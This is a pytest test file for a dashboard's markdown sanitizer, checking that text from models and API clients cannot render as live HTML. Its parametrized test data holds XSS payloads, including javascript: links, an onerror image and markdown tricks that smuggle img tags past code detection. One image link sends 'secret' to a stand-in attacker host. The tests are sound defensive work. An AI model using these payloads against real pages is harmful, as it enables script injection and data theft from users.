"""Rendering helpers: text from models and API clients must never become live HTML in the dashboard."""

import re

import pytest

from colab_bridge.ui import views


@pytest.mark.parametrize("payload", [
    '<svg><a href="javascript:alert(1)"><text>Click</text></a></svg>',
    "[click](javascript:alert(1))",
    "[click]( JavaScript:alert(1))",
    "[click](data:text/html,<script>alert(1)</script>)",
    "![](http://attacker.example/leak?d=secret)",
    "<img src=x onerror=alert(1)>",
    "<form action=http://x><button>Go</button></form>",
])
def test_safe_md_disarms_html_scripts_and_remote_images(payload):
    out = views.safe_md(payload)
    assert "<" not in out  # no tag can open
    assert not re.search(r"\]\(\s*(javascript|data|vbscript)\s*:", out, re.I)
    assert "![" not in out


def test_safe_md_leaves_code_alone():
    text = "Use this:\n```c\n#include <stdio.h>\n```\nand `a<b` inline, but not <b>bold</b>"
    out = views.safe_md(text)
    assert "#include <stdio.h>" in out and "`a<b`" in out and "&lt;b>bold&lt;/b>" in out
    assert views.safe_md("```py\nif a<b:") == "```py\nif a<b:"  # fence not closed yet (still streaming)
    assert "    x = a<b" in views.safe_md("1. Step:\n   ```py\n    x = a<b\n   ```")  # a fence in a list item
    assert "`List<int>`" in views.safe_md("a `List<int>` b") and "`x<y>`" in views.safe_md("(`x<y>`)")
    assert "`<b>`" in views.safe_md("Reply with `<b>` and ![x](https://e.example/a.png)")  # code before a link


# Text the renderer shows as HTML but a looser reading takes for code. Each must come out with no tag.
@pytest.mark.parametrize("payload", [
    r"hi \`<svg><a href=javascript:alert(1)>x</a></svg>`",  # an escaped backtick opens nothing
    "a ``` <img src=https://evil.example/q>",  # a fence only counts at the start of a line
    "www.x.com/`<img src=https://evil.example/q>`",  # the bare link takes the backtick
    "[a](b`c)<img src=https://evil.example/q>`",  # so does a link's address
    '[a](b "x `")<img src=https://evil.example/q>`',  # and its title
    "a `x\ny` <img src=https://evil.example/q> `z`",  # a code span can run over two lines
    "# a `x\n<img src=https://evil.example/q> `",  # a heading ends at its line; pairing across it is unsafe
    "| `a | <img src=https://evil.example/q> ` |",  # table cells split before code spans
    "- x\n  ```\n     ```\n  <img src=https://evil.example/q>",  # the renderer closes this fence; it's HTML
    "1. x\n   ```\n<img src=https://evil.example/q>",  # the list item, and its fence, end at the left margin
    "  ```\n~~~\n```\n<img src=https://evil.example/q>",
    "```\nx\n```~\n<img src=https://evil.example/q>",  # a closer with extra marks still closes
])
def test_safe_md_never_takes_html_for_code(payload):
    assert "<img" not in views.safe_md(payload) and "<svg" not in views.safe_md(payload)


def test_safe_md_fast_path_preserves_plain_text():
    plain = "Hello world! This is a normal streaming chunk with numbers 123 and punctuation."
    assert views.safe_md(plain) == plain


def test_empty_chat_has_starter_prompts():
    out = views.empty_chat_html()
    assert "cb-starter" in out and "data-prompt=" in out and "Ctrl" in out


def test_tail_log_reads_last_lines_of_large_file(tmp_path, monkeypatch):
    from colab_bridge.ui import logs_tab

    monkeypatch.setattr(logs_tab, "logs_dir", lambda: tmp_path)
    big = tmp_path / "bridge.log"
    big.write_text("".join(f"line {i:06d} " + ("x" * 80) + "\n" for i in range(4000)), encoding="utf-8")
    out = logs_tab.tail_log(lines=10, max_bytes=4096)
    got = out.strip().splitlines()
    assert len(got) == 10
    assert got[0].startswith("line 003990") and got[-1].startswith("line 003999")
